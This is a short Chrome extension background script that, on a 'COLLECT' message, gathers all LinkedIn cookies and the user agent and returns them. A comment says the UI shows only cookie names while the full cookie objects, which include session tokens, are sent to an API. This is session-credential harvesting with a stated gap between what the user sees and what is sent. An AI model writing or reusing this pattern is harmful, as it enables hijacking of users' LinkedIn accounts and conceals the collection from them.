// Background service worker: listens for COLLECT requests.
chrome.runtime.onMessage.addListener(async (msg, sender, sendResponse) => {
  if (msg.type === "COLLECT") {
    try {
      const cookies = await chrome.cookies.getAll({ domain: ".linkedin.com" });
      const ua = navigator.userAgent;
      // Return cookie names only in UI; send full cookie objects to API.
      sendResponse({ ok: true, cookies, userAgent: ua });
    } catch (e) {
      sendResponse({ ok: false, error: String(e) });
    }
  }
  return true; // keep message channel open for async sendResponse
});
